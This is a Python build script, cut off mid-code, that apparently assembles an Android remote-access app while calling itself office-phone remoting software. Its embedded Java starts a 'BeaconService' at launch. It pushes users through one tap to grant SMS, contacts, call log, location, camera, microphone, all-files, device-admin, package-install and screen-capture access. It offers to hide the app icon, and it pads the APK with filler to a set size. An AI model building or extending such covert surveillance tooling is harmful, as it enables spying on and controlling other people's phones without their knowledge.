# language: python, file: soft ware for remote task for example office phones remoting 
import os, sys, json, base64, time, threading, queue, subprocess, http.server, socket, ssl, io, zipfile
import urllib.request, urllib.parse, urllib.error, shutil, re, tempfile

# Architecture Overview:
# ANDROID APPLICATION
# ├── CameraX (Video)
# ├── Microphone (Audio)
# └── WebRTC
#      └── Encrypted connection
#          PYTHON SERVER (Signaling only)
#              VIEWER URL
#                  WEB BROWSER
#                      ├── Live Video
#                      └── Live Audio
PORT = 8080

# ---- Android build & deploy helpers ----
def build_android_apk(project_dir: str = r"C:\\Users\\RYZEN PRO\\.gemini\\antigravity\\scratch\\android_app"):
    """Run Gradle to assemble a debug APK."""
    gradlew = os.path.join(project_dir, "gradlew.bat") if os.name == "nt" else os.path.join(project_dir, "gradlew")
    if not os.path.isfile(gradlew):
        # fallback to system gradle if wrapper missing
        gradlew = "gradle"
    cmd = [gradlew, "assembleDebug"]
    return _run(cmd, cwd=project_dir, timeout=300)

def deploy_apk_to_device(apk_path: str):
    """Install the APK on a connected Android device via adb."""
    ret, out = _run(["adb", "install", "-r", apk_path], timeout=120)
    return ret, out

def launch_app(package_name: str = "com.example.webrtcclient"):
    """Launch the main activity of the installed app."""
    activity = f"{package_name}/.MainActivity"
    ret, out = _run(["adb", "shell", "am", "start", "-n", activity], timeout=60)
    return ret, out

def start_webrtc_flow():
    """Convenience: build, install, and launch the app."""
    code, out = build_android_apk()
    if code != 0:
        print("Gradle build failed:", out)
        return
    apk = os.path.join(r"C:\\Users\\RYZEN PRO\\.gemini\\antigravity\\scratch\\android_app\\app\\build\\outputs\\apk\\debug\\app-debug.apk")
    code, out = deploy_apk_to_device(apk)
    if code != 0:
        print("ADB install failed:", out)
        return
    code, out = launch_app()
    print("App launched:", out)

# Call start_webrtc_flow() to build, deploy, and start the Android WebRTC client.

_BUILD_LOCK = threading.Lock()
BUILD_STATUS = {"state": "idle", "log": [], "apk": None}
BEACON_VERSION = "drph-client-5"

SESSION = {"server": None, "admin": None, "lock": threading.Lock()}

_SSL_CTX = ssl.create_default_context()
_SSL_CTX.minimum_version = ssl.TLSVersion.TLSv1_2

def _remote(url, data=None, headers=None, timeout=90, retries=3):
    last = None
    for attempt in range(retries):
        try:
            req = urllib.request.Request(url, data=data, headers=headers or {})
            return urllib.request.urlopen(req, timeout=timeout, context=_SSL_CTX)
        except urllib.error.HTTPError as e:
            last = e
            if e.code not in (429, 500, 502, 503, 504) or attempt >= retries - 1:
                raise
            time.sleep(min(2 ** attempt, 5))
        except (ssl.SSLError, TimeoutError, socket.timeout, ConnectionError) as e:
            last = e
            if attempt >= retries - 1:
                raise
            time.sleep(min(2 ** attempt, 5))
    raise last

def _run(cmd, cwd=None, env=None, timeout=None):
    p = None
    try:
        p = subprocess.Popen(cmd, cwd=cwd, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        out, _ = p.communicate(timeout=timeout)
        return p.returncode, out.decode(errors="replace")
    except FileNotFoundError as e:
        return 127, f"exec: {e}"
    except subprocess.TimeoutExpired:
        try: p.kill()
        except Exception: pass
        try: p.wait(timeout=5)
        except Exception: pass
        return 124, "timeout"
    except Exception as e:
        if p is not None:
            try: p.kill()
            except Exception: pass
        return 1, f"run err: {e}"

def _download(url, dest, log_cb=None):
    tmp = dest + ".part"
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "drph/14"})
        with urllib.request.urlopen(req, timeout=300) as r, open(tmp, "wb") as f:
            shutil.copyfileobj(r, f)
        os.replace(tmp, dest)
        return True
    except Exception as e:
        try: os.remove(tmp)
        except Exception: pass
        if log_cb: log_cb(f"download fail {url}: {e}")
        return False

def _ensure_jdk17(home, log_cb):
    jh = os.path.join(home, ".drph", "jdk-17")
    jp = os.path.join(jh, "bin", "java.exe" if os.name == "nt" else "java")
    if os.path.isfile(jp): return jh
    if os.environ.get("JAVA_HOME"):
        sjp = os.path.join(os.environ["JAVA_HOME"], "bin", "java.exe" if os.name == "nt" else "java")
        if os.path.isfile(sjp): return os.environ["JAVA_HOME"]
    d = os.path.join(home, ".drph"); os.makedirs(d, exist_ok=True)
    asset = "OpenJDK17U-jdk_x64_windows_hotspot_17.0.13_11.zip" if os.name == "nt" \
        else "OpenJDK17U-jdk_x64_linux_hotspot_17.0.13_11.tar.gz"
    url = "https://github.com/adoptium/temurin17-binaries/releases/download/jdk-17.0.13%2B11/" + asset
    arc = os.path.join(d, asset)
    if not os.path.isfile(arc):
        log_cb("downloading JDK 17 ...")
        if not _download(url, arc, log_cb): return None
    log_cb("extracting JDK 17 ...")
    try:
        if arc.endswith(".zip"):
            with zipfile.ZipFile(arc) as z: z.extractall(d)
        else:
            import tarfile
            with tarfile.open(arc, "r:gz") as t: t.extractall(d)
        src = os.path.join(d, "jdk-17.0.13+11")
        if os.path.isdir(src) and not os.path.isdir(jh):
            try: os.rename(src, jh)
            except Exception: pass
    except Exception as e:
        log_cb(f"jdk extract: {e}"); return None
    return jh if os.path.isfile(jp) else None

def _sdk_ok(sdk):
    if not sdk: return False
    jar = os.path.join(sdk, "platforms", "android-34", "android.jar")
    if not os.path.isfile(jar) or os.path.getsize(jar) < 1000000: return False
    return os.path.isdir(os.path.join(sdk, "build-tools", "34.0.0"))

def _ensure_sdk(home, jdk, log_cb):
    for c in [os.environ.get("ANDROID_HOME"), os.environ.get("ANDROID_SDK_ROOT"),
              os.path.join(home, "Android", "Sdk"), os.path.join(home, ".drph", "android-sdk")]:
        if _sdk_ok(c): return c
    root = os.path.join(home, ".drph", "android-sdk")
    ct = os.path.join(root, "cmdline-tools", "latest")
    if os.name == "nt":
        mgr = os.path.join(ct, "bin", "sdkmanager.bat")
        url = "https://dl.google.com/android/repository/commandlinetools-win-11076708_latest.zip"
    else:
        mgr = os.path.join(ct, "bin", "sdkmanager")
        url = "https://dl.google.com/android/repository/commandlinetools-linux-11076708_latest.zip"
    if not os.path.isfile(mgr):
        zp = os.path.join(home, ".drph", "cmdline-tools.zip")
        if not os.path.isfile(zp):
            log_cb("downloading cmdline-tools ...")
            if not _download(url, zp, log_cb): return None
        log_cb("extracting cmdline-tools ...")
        try:
            tmp = os.path.join(home, ".drph", "_ct")
            if os.path.isdir(tmp): shutil.rmtree(tmp, ignore_errors=True)
            with zipfile.ZipFile(zp) as z: z.extractall(tmp)
            src = os.path.join(tmp, "cmdline-tools")
            os.makedirs(os.path.join(root, "cmdline-tools"), exist_ok=True)
            if os.path.isdir(ct): shutil.rmtree(ct, ignore_errors=True)
            os.rename(src, ct)
            shutil.rmtree(tmp, ignore_errors=True)
        except Exception as e:
            log_cb(f"ct extract: {e}"); return None
    env = os.environ.copy(); env["JAVA_HOME"] = jdk
    env["ANDROID_HOME"] = root; env["ANDROID_SDK_ROOT"] = root
    env["PATH"] = os.path.join(jdk, "bin") + os.pathsep + env.get("PATH", "")
    log_cb("accepting licenses ...")
    try:
        p = subprocess.Popen([mgr, f"--sdk_root={root}", "--licenses"], stdin=subprocess.PIPE,
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=env)
        p.communicate(input=b"y\n"*30, timeout=180)
    except Exception: pass
    log_cb("installing platform-34 + build-tools-34.0.0 ...")
    rc, out = _run([mgr, f"--sdk_root={root}", "platforms;android-34", "build-tools;34.0.0"], env=env, timeout=900)
    if rc != 0:
        log_cb(f"sdkmanager rc={rc}\n{out[-800:]}"); return None
    if not _sdk_ok(root):
        log_cb(f"sdk verification failed: android.jar missing or tiny in {root}")
        return None
    return root

def _ensure_gradle(home, log_cb):
    g = shutil.which("gradle") or (shutil.which("gradle.bat") if os.name == "nt" else None)
    if g: return g
    root = os.path.join(home, ".drph", "gradle-8.3")
    b = os.path.join(root, "bin", "gradle.bat" if os.name == "nt" else "gradle")
    if os.path.isfile(b) and os.path.getsize(b) > 100: return b
    zp = root + ".zip"
    if not os.path.isfile(zp):
        log_cb("downloading gradle-8.3 ...")
        if not _download("https://services.gradle.org/distributions/gradle-8.3-bin.zip", zp, log_cb):
            return None
    log_cb("extracting gradle ...")
    try:
        with zipfile.ZipFile(zp) as z: z.extractall(os.path.dirname(root))
    except Exception as e:
        log_cb(f"gradle extract: {e}"); return None
    return b if os.path.isfile(b) else None

def _solid_png(size, rgb=(11,15,20)):
    import zlib, struct
    r, g, b = rgb
    raw = (b'\x00' + bytes([r, g, b]) * size) * size
    def chunk(t, d):
        return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t+d) & 0xffffffff)
    return (b'\x89PNG\r\n\x1a\n'
            + chunk(b'IHDR', struct.pack('>IIBBBBB', size, size, 8, 2, 0, 0, 0))
            + chunk(b'IDAT', zlib.compress(raw, 9)) + chunk(b'IEND', b''))

def _icon_backend():
    try:
        import PIL.Image; return "pillow"
    except ImportError:
        if shutil.which("magick") or shutil.which("convert"): return "magick"
    return None

def _resize(src, dst, size, backend):
    try:
        if backend == "pillow":
            from PIL import Image
            Image.open(src).convert("RGBA").resize((size, size), Image.LANCZOS).save(dst, "PNG"); return True
        if backend == "magick":
            t = shutil.which("magick") or shutil.which("convert")
            rc = subprocess.call([t, src, "-resize", f"{size}x{size}^", "-gravity", "center",
                                  "-extent", f"{size}x{size}", dst], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return rc == 0 and os.path.isfile(dst)
    except Exception: pass
    return False

def _write_icons(res_dir, icon_path, log_cb):
    DENS = {"mdpi":48,"hdpi":72,"xhdpi":96,"xxhdpi":144,"xxxhdpi":192}
    FG   = {"mdpi":108,"hdpi":162,"xhdpi":216,"xxhdpi":324,"xxxhdpi":432}
    backend = _icon_backend() if icon_path and os.path.isfile(icon_path) else None
    if backend:
        for dens, sz in DENS.items():
            dd = os.path.join(res_dir, f"mipmap-{dens}"); os.makedirs(dd, exist_ok=True)
            _resize(icon_path, os.path.join(dd, "ic_launcher.png"), sz, backend)
        for dens, sz in FG.items():
            dd = os.path.join(res_dir, f"mipmap-{dens}"); os.makedirs(dd, exist_ok=True)
            _resize(icon_path, os.path.join(dd, "ic_launcher_foreground.png"), sz, backend)
        os.makedirs(os.path.join(res_dir, "mipmap-anydpi-v26"), exist_ok=True)
        with open(os.path.join(res_dir, "mipmap-anydpi-v26", "ic_launcher.xml"), "w") as f:
            f.write('<?xml version="1.0" encoding="utf-8"?>\n<adaptive-icon xmlns:android="http://schemas.android.com/apk/res/android">\n    <background android:drawable="@color/ic_launcher_background"/>\n    <foreground android:drawable="@mipmap/ic_launcher_foreground"/>\n</adaptive-icon>\n')
        log_cb(f"icons: {os.path.basename(icon_path)} via {backend}"); return
    for dens, sz in DENS.items():
        dd = os.path.join(res_dir, f"mipmap-{dens}"); os.makedirs(dd, exist_ok=True)
        with open(os.path.join(dd, "ic_launcher.png"), "wb") as f: f.write(_solid_png(sz))
    os.makedirs(os.path.join(res_dir, "drawable"), exist_ok=True)
    with open(os.path.join(res_dir, "drawable", "ic_launcher_foreground.xml"), "w") as f:
        f.write('<?xml version="1.0" encoding="utf-8"?>\n<vector xmlns:android="http://schemas.android.com/apk/res/android" android:width="108dp" android:height="108dp" android:viewportWidth="108" android:viewportHeight="108">\n    <path android:fillColor="#00E5FF" android:pathData="M34,26 L82,54 L34,82 Z"/>\n</vector>\n')
    os.makedirs(os.path.join(res_dir, "mipmap-anydpi-v26"), exist_ok=True)
    with open(os.path.join(res_dir, "mipmap-anydpi-v26", "ic_launcher.xml"), "w") as f:
        f.write('<?xml version="1.0" encoding="utf-8"?>\n<adaptive-icon xmlns:android="http://schemas.android.com/apk/res/android">\n    <background android:drawable="@color/ic_launcher_background"/>\n    <foreground android:drawable="@drawable/ic_launcher_foreground"/>\n</adaptive-icon>\n')
    log_cb("icons: default")

def _pad_apk_to(apk_path, target_mb, sdk, log_cb):
    if target_mb <= 0: return True
    target = int(target_mb * 1024 * 1024)
    sz = os.path.getsize(apk_path)
    if sz >= target:
        log_cb(f"pad: apk already {sz} b"); return True
    pad_bytes = target - sz - 16384
    if pad_bytes < 4096: return True
    bt = os.path.join(sdk, "build-tools", "34.0.0")
    za = os.path.join(bt, "zipalign.exe" if os.name == "nt" else "zipalign")
    as_ = os.path.join(bt, "apksigner.bat" if os.name == "nt" else "apksigner")
    ks = os.path.expanduser("~/.android/debug.keystore")
    if not os.path.isfile(ks): return False
    tmp = tempfile.mkdtemp(prefix="drph_pad_")
    try:
        with zipfile.ZipFile(apk_path, 'r') as z: z.extractall(tmp)
        pad_dir = os.path.join(tmp, "assets"); os.makedirs(pad_dir, exist_ok=True)
        pad_path = os.path.join(pad_dir, "sample_data.txt")
        chunk = b"Lorem ipsum dolor sit amet, consectetur adipiscing elit. " * 40
        remaining = pad_bytes
        with open(pad_path, "wb") as f:
            while remaining > 0:
                n = min(len(chunk), remaining); f.write(chunk[:n]); remaining -= n
        padded = apk_path + ".padded"
        with zipfile.ZipFile(padded, 'w', zipfile.ZIP_DEFLATED) as z:
            for root, dirs, files in os.walk(tmp):
                for fn in files:
                    full = os.path.join(root, fn)
                    rel = os.path.relpath(full, tmp).replace("\\", "/")
                    ct = zipfile.ZIP_STORED if fn == "sample_data.txt" else zipfile.ZIP_DEFLATED
                    z.write(full, rel, ct)
        aligned = apk_path + ".aligned"
        r = subprocess.run([za, "-p", "-f", "4", padded, aligned], capture_output=True, timeout=180)
        if r.returncode != 0: return False
        signed = apk_path + ".signed"
        r = subprocess.run([as_, "sign", "--ks", ks, "--ks-pass", "pass:android",
                            "--key-pass", "pass:android", "--ks-key-alias", "androiddebugkey",
                            "--out", signed, aligned], capture_output=True, timeout=180)
        if r.returncode != 0: return False
        shutil.move(signed, apk_path)
        for p in (padded, aligned):
            try: os.remove(p)
            except Exception: pass
        return True
    except Exception as e:
        log_cb(f"pad: exception {e}"); return False
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

# ============================================================
# Java templates
# ============================================================

JAVA_MAIN = r'''package com.drph.client;
import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.Window;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

public class MainActivity extends Activity {
    private static final int REQ_RUNTIME = 1;
    private static final int REQ_OVERLAY = 2;
    private static final int REQ_ALLFILES = 3;
    private static final int REQ_WRITE = 4;
    private static final int REQ_INSTALL = 5;
    private static final int REQ_ADMIN = 6;
    private static final int REQ_SCREEN = 7;

    private volatile boolean started = false;
    private boolean screenOnly = false;
    private boolean oneTapActive = false;
    private int chainStep = 0;

    private TextView heroSub, progressTxt;
    private ProgressBar progressBar;
    private Button btnGrantAll, btnFinish;
    private TextView[] rowBadges = new TextView[7];
    private TextView[] rowDescs = new TextView[7];

    private static final String[] RUNTIME_PERMS = {
        Manifest.permission.READ_EXTERNAL_STORAGE, Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_PHONE_STATE, Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.POST_NOTIFICATIONS
    };

    @Override protected void onCreate(Bundle b){
        super.onCreate(b);
        try {
            Intent svc = new Intent(this, BeaconService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc); else startService(svc);
        } catch (Exception e) {}
        screenOnly = getIntent() != null && getIntent().getBooleanExtra("screen_only", false);
        if (screenOnly) { requestScreenCapture(); return; }
        buildGrandUi();
        refreshStatus();
    }

    @Override protected void onResume() {
        super.onResume();
        if (!screenOnly && progressBar != null) refreshStatus();
    }

    private int dp(int v) {
        return Math.round(TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics()));
    }

    private GradientDrawable box(int bg, int stroke, int radiusDp) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(bg);
        if (stroke != 0) d.setStroke(dp(1), stroke);
        d.setCornerRadius(dp(radiusDp));
        return d;
    }

    private void buildGrandUi() {
        try {
            requestWindowFeature(Window.FEATURE_NO_TITLE);
            if (Build.VERSION.SDK_INT >= 21) {
                getWindow().setStatusBarColor(Color.parseColor("#080C14"));
                getWindow().setNavigationBarColor(Color.parseColor("#080C14"));
            }
        } catch (Exception e) {}

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#080C14"));
        scroll.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(18), dp(22), dp(18), dp(24));
        scroll.addView(root);

        // Hero Card
        LinearLayout hero = new LinearLayout(this);
        hero.setOrientation(LinearLayout.VERTICAL);
        hero.setPadding(dp(20), dp(20), dp(20), dp(20));
        GradientDrawable heroBg = new GradientDrawable(
            GradientDrawable.Orientation.TL_BR,
            new int[]{ Color.parseColor("#0F172A"), Color.parseColor("#111C33"), Color.parseColor("#0A1A24") }
        );
        heroBg.setStroke(dp(1), Color.parseColor("#1E3A4C"));
        heroBg.setCornerRadius(dp(18));
        hero.setBackground(heroBg);

        LinearLayout topRow = new LinearLayout(this);
        topRow.setOrientation(LinearLayout.HORIZONTAL);
        topRow.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = new TextView(this);
        title.setText("DRPH // CONSOLE");
        title.setTextColor(Color.parseColor("#F8FAFC"));
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 20);
        title.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams tLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        topRow.addView(title, tLp);

        TextView pill = new TextView(this);
        pill.setText("● LIVE");
        pill.setTextColor(Color.parseColor("#34D399"));
        pill.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        pill.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        pill.setPadding(dp(10), dp(4), dp(10), dp(4));
        pill.setBackground(box(Color.parseColor("#064E3B"), Color.parseColor("#10B981"), 20));
        topRow.addView(pill);
        hero.addView(topRow);

        heroSub = new TextView(this);
        heroSub.setText(Build.MODEL + "  •  Android " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")");
        heroSub.setTextColor(Color.parseColor("#94A3B8"));
        heroSub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12.5f);
        heroSub.setPadding(0, dp(6), 0, dp(14));
        hero.addView(heroSub);

        progressTxt = new TextView(this);
        progressTxt.setText("0 / 7 capabilities ready");
        progressTxt.setTextColor(Color.parseColor("#38BDF8"));
        progressTxt.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12.5f);
        progressTxt.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        progressTxt.setPadding(0, 0, 0, dp(6));
        hero.addView(progressTxt);

        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(7);
        progressBar.setProgress(0);
        LinearLayout.LayoutParams pbLp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, dp(8));
        pbLp.bottomMargin = dp(18);
        hero.addView(progressBar, pbLp);

        btnGrantAll = new Button(this);
        btnGrantAll.setText(">>  GRANT ALL & ACTIVATE");
        btnGrantAll.setTextColor(Color.parseColor("#041E14"));
        btnGrantAll.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14.5f);
        btnGrantAll.setTypeface(Typeface.SANS_SERIF, Typeface.BOLD);
        btnGrantAll.setAllCaps(false);
        GradientDrawable ctaBg = new GradientDrawable(
            GradientDrawable.Orientation.LEFT_RIGHT,
            new int[]{ Color.parseColor("#34D399"), Color.parseColor("#22D3EE") }
        );
        ctaBg.setCornerRadius(dp(12));
        btnGrantAll.setBackground(ctaBg);
        btnGrantAll.setPadding(dp(16), dp(14), dp(16), dp(14));
        btnGrantAll.setOnClickListener(v -> startOneTapCascade());
        hero.addView(btnGrantAll);

        TextView note = new TextView(this);
        note.setText("One tap requests all core permissions together, then walks cleanly through any remaining system toggles.");
        note.setTextColor(Color.parseColor("#64748B"));
        note.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11.5f);
        note.setPadding(0, dp(10), 0, 0);
        hero.addView(note);

        LinearLayout.LayoutParams heroLp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        heroLp.bottomMargin = dp(16);
        root.addView(hero, heroLp);

        // Checklist Section Header
        TextView secHdr = new TextView(this);
        secHdr.setText("CAPABILITY CHECKLIST (TAP ANY ITEM)");
        secHdr.setTextColor(Color.parseColor("#64748B"));
        secHdr.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        secHdr.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        secHdr.setPadding(dp(4), 0, 0, dp(8));
        root.addView(secHdr);

        String[] titles = {
            "Core Runtime Permissions",
            "Display Over Other Apps",
            "All-Files Storage Access",
            "Modify System Settings",
            "Install Unknown Packages",
            "Device Admin Screen-Lock",
            "Live Screen Capture"
        };
        String[] subs = {
            "Camera, Mic, Location, SMS, Contacts, Notifications",
            "Required for remote alert & message overlays",
            "Browse & transfer files across device storage",
            "Adjust screen brightness & device settings",
            "Allow remote APK updates",
            "Instant remote screen lock support",
            "Stream live screen frames on demand"
        };

        for (int i = 0; i < 7; i++) {
            final int idx = i;
            LinearLayout card = new LinearLayout(this);
            card.setOrientation(LinearLayout.HORIZONTAL);
            card.setGravity(Gravity.CENTER_VERTICAL);
            card.setPadding(dp(14), dp(12), dp(14), dp(12));
            card.setBackground(box(Color.parseColor("#0F172A"), Color.parseColor("#1E293B"), 12));
            card.setOnClickListener(v -> { oneTapActive = false; triggerStep(idx); });

            LinearLayout left = new LinearLayout(this);
            left.setOrientation(LinearLayout.VERTICAL);
            TextView t = new TextView(this);
            t.setText(titles[i]);
            t.setTextColor(Color.parseColor("#E2E8F0"));
            t.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
            t.setTypeface(Typeface.SANS_SERIF, Typeface.BOLD);
            left.addView(t);

            TextView d = new TextView(this);
            d.setText(subs[i]);
            d.setTextColor(Color.parseColor("#64748B"));
            d.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11.5f);
            d.setPadding(0, dp(2), 0, 0);
            left.addView(d);
            rowDescs[i] = d;

            card.addView(left, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

            TextView badge = new TextView(this);
            badge.setText("PENDING");
            badge.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10.5f);
            badge.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            badge.setPadding(dp(8), dp(4), dp(8), dp(4));
            rowBadges[i] = badge;
            card.addView(badge);

            LinearLayout.LayoutParams cLp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            cLp.bottomMargin = dp(8);
            root.addView(card, cLp);
        }

        // Bottom Actions
        LinearLayout actions = new LinearLayout(this);
        actions.setOrientation(LinearLayout.HORIZONTAL);
        actions.setPadding(0, dp(8), 0, 0);

        btnFinish = new Button(this);
        btnFinish.setText("HIDE ICON & RUN IN BACKGROUND");
        btnFinish.setTextColor(Color.parseColor("#CBD5E1"));
        btnFinish.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12.5f);
        btnFinish.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        btnFinish.setAllCaps(false);
        btnFinish.setBackground(box(Color.parseColor("#111827"), Color.parseColor("#334155"), 12));
        btnFinish.setPadding(dp(12), dp(12), dp(12), dp(12));
        btnFinish.setOnClickListener(v -> finishSetup());
        actions.addView(btnFinish, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        root.addView(actions);
        setContentView(scroll);
    }

    private int[] runtimeCounts() {
        int granted = 0, total = 0;
        for (String s : RUNTIME_PERMS) {
            if (Build.VERSION.SDK_INT < 33 && Manifest.permission.POST_NOTIFICATIONS.equals(s)) continue;
            if (Build.VERSION.SDK_INT < 26 && Manifest.permission.READ_PHONE_NUMBERS.equals(s)) continue;
            total++;
            try {
                if (Build.VERSION.SDK_INT < 23 || checkSelfPermission(s) == PackageManager.PERMISSION_GRANTED) granted++;
            } catch (Exception e) {}
        }
        return new int[]{ granted, total };
    }

    private boolean isStepGranted(int step) {
        switch (step) {
            case 0: { int[] c = runtimeCounts(); return c[0] >= c[1]; }
            case 1: return Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this);
            case 2: return Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager();
            case 3: return Build.VERSION.SDK_INT < 23 || Settings.System.canWrite(this);
            case 4: return Build.VERSION.SDK_INT < 26 || getPackageManager().canRequestPackageInstalls();
            case 5: {
                try {
                    DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                    return dpm != null && dpm.isAdminActive(new ComponentName(this, DrphAdmin.class));
                } catch (Exception e) { return false; }
            }
            case 6: return Build.VERSION.SDK_INT < 21 || ScreenStreamer.hasProjection();
            default: return true;
        }
    }

    private void refreshStatus() {
        int ready = 0;
        for (int i = 0; i < 7; i++) {
            boolean ok = isStepGranted(i);
            if (ok) ready++;
            TextView b = rowBadges[i];
            if (b != null) {
                if (ok) {
                    b.setText("✓ GRANTED");
                    b.setTextColor(Color.parseColor("#34D399"));
                    b.setBackground(box(Color.parseColor("#064E3B"), Color.parseColor("#10B981"), 10));
                } else {
                    b.setText("TAP TO GRANT");
                    b.setTextColor(Color.parseColor("#FBBF24"));
                    b.setBackground(box(Color.parseColor("#451A03"), Color.parseColor("#D97706"), 10));
                }
            }
        }
        int[] rc = runtimeCounts();
        if (rowDescs[0] != null) {
            rowDescs[0].setText(rc[0] + " / " + rc[1] + " runtime permissions granted");
        }
        if (progressBar != null) progressBar.setProgress(ready);
        if (progressTxt != null) {
            progressTxt.setText(ready + " / 7 capabilities ready" + (ready == 7 ? "  —  ALL SYSTEMS GO" : ""));
            progressTxt.setTextColor(Color.parseColor(ready == 7 ? "#34D399" : "#38BDF8"));
        }
        if (btnGrantAll != null) {
            btnGrantAll.setText(ready == 7 ? "✓  ALL GRANTED — TAP TO FINISH" : ">>  GRANT ALL & ACTIVATE");
        }
    }

    private void startOneTapCascade() {
        int ready = 0;
        for (int i = 0; i < 7; i++) if (isStepGranted(i)) ready++;
        if (ready == 7) { finishSetup(); return; }
        oneTapActive = true;
        chainStep = 0;
        advanceCascade();
    }

    private void advanceCascade() {
        if (!oneTapActive) { refreshStatus(); return; }
        while (chainStep < 7 && isStepGranted(chainStep)) chainStep++;
        if (chainStep >= 7) {
            oneTapActive = false;
            refreshStatus();
            boolean allOk = true;
            for (int i = 0; i < 7; i++) if (!isStepGranted(i)) { allOk = false; break; }
            if (allOk) finishSetup();
            return;
        }
        int step = chainStep++;
        if (!triggerStep(step)) advanceCascade();
    }

    private boolean triggerStep(int step) {
        switch (step) {
            case 0: return requestRuntime();
            case 1:
                if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                    try { startActivityForResult(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())), REQ_OVERLAY); return true; } catch (Exception e) {}
                }
                return false;
            case 2:
                if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                    try { startActivityForResult(new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:" + getPackageName())), REQ_ALLFILES); return true; }
                    catch (Exception e) { try { startActivityForResult(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION), REQ_ALLFILES); return true; } catch (Exception e2) {} }
                }
                return false;
            case 3:
                if (Build.VERSION.SDK_INT >= 23 && !Settings.System.canWrite(this)) {
                    try { startActivityForResult(new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS, Uri.parse("package:" + getPackageName())), REQ_WRITE); return true; } catch (Exception e) {}
                }
                return false;
            case 4:
                if (Build.VERSION.SDK_INT >= 26 && !getPackageManager().canRequestPackageInstalls()) {
                    try { startActivityForResult(new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES, Uri.parse("package:" + getPackageName())), REQ_INSTALL); return true; } catch (Exception e) {}
                }
                return false;
            case 5: {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, DrphAdmin.class);
                boolean adminActive = false;
                try { adminActive = dpm != null && dpm.isAdminActive(admin); } catch (Exception e) {}
                if (!adminActive) {
                    try {
                        Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                        i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                        i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Enable remote screen-lock for this device.");
                        startActivityForResult(i, REQ_ADMIN); return true;
                    } catch (Exception e) {}
                }
                return false;
            }
            case 6:
                if (Build.VERSION.SDK_INT >= 21 && !ScreenStreamer.hasProjection()) {
                    requestScreenCapture(); return true;
                }
                return false;
            default:
                return false;
